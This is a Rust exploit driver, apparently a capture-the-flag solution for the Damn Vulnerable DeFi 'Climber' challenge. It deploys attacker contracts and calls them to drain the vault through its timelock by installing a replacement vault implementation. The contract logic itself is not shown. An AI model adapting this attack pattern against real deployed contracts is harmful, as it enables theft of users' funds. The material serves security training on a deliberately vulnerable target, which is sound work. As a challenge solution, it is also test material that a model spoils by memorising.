//! Damn Vulnerable DeFi — Climber.
//!
//! Drain the vault through its own timelock.

use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::climber::*;

alloy::sol!(
    #[sol(rpc)]
    ClimberExploit,
    "out/DvdClimber.sol/ClimberExploit.json"
);
alloy::sol!(
    #[sol(rpc)]
    ClimberVaultExploit,
    "out/DvdClimber.sol/ClimberVaultExploit.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let setup = crate::clanker::roles()?;
        let provider = setup.provider().clone();
        let replacement = ClimberVaultExploit::deploy(provider.clone()).await?;
        let exploit = ClimberExploit::deploy(provider.clone()).await?;
        exploit
            .attack(
                target.timelock,
                target.address,
                target.token,
                target.recovery,
                *replacement.address(),
            )
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
